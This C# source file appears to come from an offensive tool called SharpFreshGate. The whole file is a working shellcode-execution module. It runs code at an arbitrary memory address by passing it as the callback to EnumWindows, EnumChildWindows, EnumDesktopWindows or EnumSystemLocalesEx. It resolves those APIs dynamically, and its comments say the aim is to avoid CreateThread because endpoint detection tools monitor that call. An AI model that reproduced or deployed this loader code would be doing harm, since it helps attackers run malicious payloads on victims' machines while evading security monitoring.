/**
 * CallbackExecutor.cs - Shellcode execution using Windows callback functions
 * 
 * Uses EnumWindows and other callback-based APIs to execute shellcode
 * instead of CreateThread, which is heavily monitored by EDRs.
 */

using System;
using System.Runtime.InteropServices;

namespace SharpFreshGate.Execution
{
    /// <summary>
    /// Different callback methods for shellcode execution
    /// </summary>
    public enum ExecutionMethod
    {
        EnumWindows,
        EnumChildWindows,
        EnumDesktopWindows,
        EnumSystemLocales,
        EnumDateFormats,
        CreateThread  // Fallback
    }

    public static class CallbackExecutor
    {
        // Additional callback delegates
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        private delegate bool EnumWindowsProc(IntPtr hWnd, IntPtr lParam);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        private delegate bool EnumChildWindowsProc(IntPtr hWnd, IntPtr lParam);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        private delegate bool EnumDesktopProc(IntPtr lpszDesktop, IntPtr lParam);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        private delegate bool EnumLocalesProc(IntPtr lpLocaleString);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        private delegate bool EnumDateFormatsProc(IntPtr lpDateFormatString);

        // Dynamic delegate for user32.dll callbacks
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        private delegate bool DEnumChildWindows(IntPtr hWndParent, IntPtr lpEnumFunc, IntPtr lParam);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        private delegate bool DEnumDesktopWindows(IntPtr hDesktop, IntPtr lpfn, IntPtr lParam);

        // kernel32 callbacks
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        private delegate bool DEnumSystemLocalesEx(IntPtr lpLocaleEnumProc, uint dwFlags, IntPtr lParam, IntPtr lpReserved);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        private delegate bool DEnumDateFormatsEx(IntPtr lpDateFmtEnumProc, uint Locale, uint dwFlags);

        /// <summary>
        /// Executes code at the specified address using a callback-based method
        /// </summary>
        public static bool Execute(IntPtr codeAddress, ExecutionMethod method = ExecutionMethod.EnumWindows)
        {
            Core.Logger.Info($"Executing code at 0x{codeAddress.ToString("X")} using {method}");

            try
            {
                switch (method)
                {
                    case ExecutionMethod.EnumWindows:
                        return ExecuteViaEnumWindows(codeAddress);

                    case ExecutionMethod.EnumChildWindows:
                        return ExecuteViaEnumChildWindows(codeAddress);

                    case ExecutionMethod.EnumDesktopWindows:
                        return ExecuteViaEnumDesktopWindows(codeAddress);

                    case ExecutionMethod.EnumSystemLocales:
                        return ExecuteViaEnumSystemLocales(codeAddress);

                    case ExecutionMethod.CreateThread:
                        return ExecuteViaCreateThread(codeAddress);

                    default:
                        Core.Logger.Error($"Unknown execution method: {method}");
                        return false;
                }
            }
            catch (Exception ex)
            {
                Core.Logger.Error($"Execution failed: {ex.Message}");
                return false;
            }
        }

        /// <summary>
        /// Execute via EnumWindows callback - most common and reliable
        /// </summary>
        private static bool ExecuteViaEnumWindows(IntPtr codeAddress)
        {
            Core.Logger.Info("Using EnumWindows callback for execution...");

            // Create a delegate that points to our shellcode
            // The shellcode will be called as an EnumWindowsProc
            var callback = Marshal.GetDelegateForFunctionPointer<Core.DynamicInvoke.EnumWindowsProc>(codeAddress);

            // Call EnumWindows with our shellcode as the callback
            bool result = Core.DynamicInvoke.EnumWindows(callback, IntPtr.Zero);

            // Note: EnumWindows returning false just means enumeration stopped
            // This is expected since our shellcode doesn't return true to continue
            Core.Logger.Success("EnumWindows callback executed");
            return true;
        }

        /// <summary>
        /// Execute via EnumChildWindows callback
        /// </summary>
        private static bool ExecuteViaEnumChildWindows(IntPtr codeAddress)
        {
            Core.Logger.Info("Using EnumChildWindows callback for execution...");

            IntPtr user32 = GetModuleHandleInternal("user32.dll");
            if (user32 == IntPtr.Zero)
            {
                // Load user32 if not already loaded
                user32 = LoadLibraryInternal("user32.dll");
            }

            IntPtr enumChildWindowsAddr = GetProcAddressInternal(user32, "EnumChildWindows");
            if (enumChildWindowsAddr == IntPtr.Zero)
            {
                Core.Logger.Error("Could not find EnumChildWindows");
                return false;
            }

            var enumChildWindows = Marshal.GetDelegateForFunctionPointer<DEnumChildWindows>(enumChildWindowsAddr);

            // Pass code address as the callback (casted to IntPtr for the lpEnumFunc parameter)
            // EnumChildWindows(NULL, lpEnumFunc, 0) will enumerate desktop windows
            enumChildWindows(IntPtr.Zero, codeAddress, IntPtr.Zero);

            Core.Logger.Success("EnumChildWindows callback executed");
            return true;
        }

        /// <summary>
        /// Execute via EnumDesktopWindows callback
        /// </summary>
        private static bool ExecuteViaEnumDesktopWindows(IntPtr codeAddress)
        {
            Core.Logger.Info("Using EnumDesktopWindows callback for execution...");

            IntPtr user32 = GetModuleHandleInternal("user32.dll");
            if (user32 == IntPtr.Zero)
            {
                user32 = LoadLibraryInternal("user32.dll");
            }

            IntPtr enumDesktopWindowsAddr = GetProcAddressInternal(user32, "EnumDesktopWindows");
            if (enumDesktopWindowsAddr == IntPtr.Zero)
            {
                Core.Logger.Error("Could not find EnumDesktopWindows");
                return false;
            }

            var enumDesktopWindows = Marshal.GetDelegateForFunctionPointer<DEnumDesktopWindows>(enumDesktopWindowsAddr);

            // NULL desktop handle = current desktop
            enumDesktopWindows(IntPtr.Zero, codeAddress, IntPtr.Zero);

            Core.Logger.Success("EnumDesktopWindows callback executed");
            return true;
        }

        /// <summary>
        /// Execute via EnumSystemLocalesEx callback
        /// </summary>
        private static bool ExecuteViaEnumSystemLocales(IntPtr codeAddress)
        {
            Core.Logger.Info("Using EnumSystemLocalesEx callback for execution...");

            IntPtr kernel32 = GetModuleHandleInternal("kernel32.dll");
            IntPtr enumLocalesAddr = GetProcAddressInternal(kernel32, "EnumSystemLocalesEx");
            
            if (enumLocalesAddr == IntPtr.Zero)
            {
                Core.Logger.Error("Could not find EnumSystemLocalesEx");
                return false;
            }

            var enumSystemLocalesEx = Marshal.GetDelegateForFunctionPointer<DEnumSystemLocalesEx>(enumLocalesAddr);

            // LOCALE_ALL = 0
            enumSystemLocalesEx(codeAddress, 0, IntPtr.Zero, IntPtr.Zero);

            Core.Logger.Success("EnumSystemLocalesEx callback executed");
            return true;
        }

        /// <summary>
        /// Fallback: Execute via CreateThread (heavily monitored but reliable)
        /// </summary>
        private static bool ExecuteViaCreateThread(IntPtr codeAddress)
        {
            Core.Logger.Info("Using CreateThread for execution (fallback)...");

            uint threadId = 0;
            IntPtr hThread = Core.DynamicInvoke.CreateThread(
                IntPtr.Zero,
                0,
                codeAddress,
                IntPtr.Zero,
                0,
                out threadId);

            if (hThread == IntPtr.Zero)
            {
                Core.Logger.Error($"CreateThread failed. Error: {Marshal.GetLastWin32Error()}");
                return false;
            }

            Core.Logger.Success($"Thread created with ID: {threadId}");

            // Wait for thread completion
            Core.DynamicInvoke.WaitForSingleObject(hThread, 0xFFFFFFFF); // INFINITE

            Core.DynamicInvoke.CloseHandle(hThread);
            return true;
        }

        // Internal helper imports for module resolution
        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, EntryPoint = "GetModuleHandleW")]
        private static extern IntPtr GetModuleHandleInternal(string lpModuleName);

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, EntryPoint = "LoadLibraryW")]
        private static extern IntPtr LoadLibraryInternal(string lpFileName);

        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, EntryPoint = "GetProcAddress")]
        private static extern IntPtr GetProcAddressInternal(IntPtr hModule, string procName);
    }
}
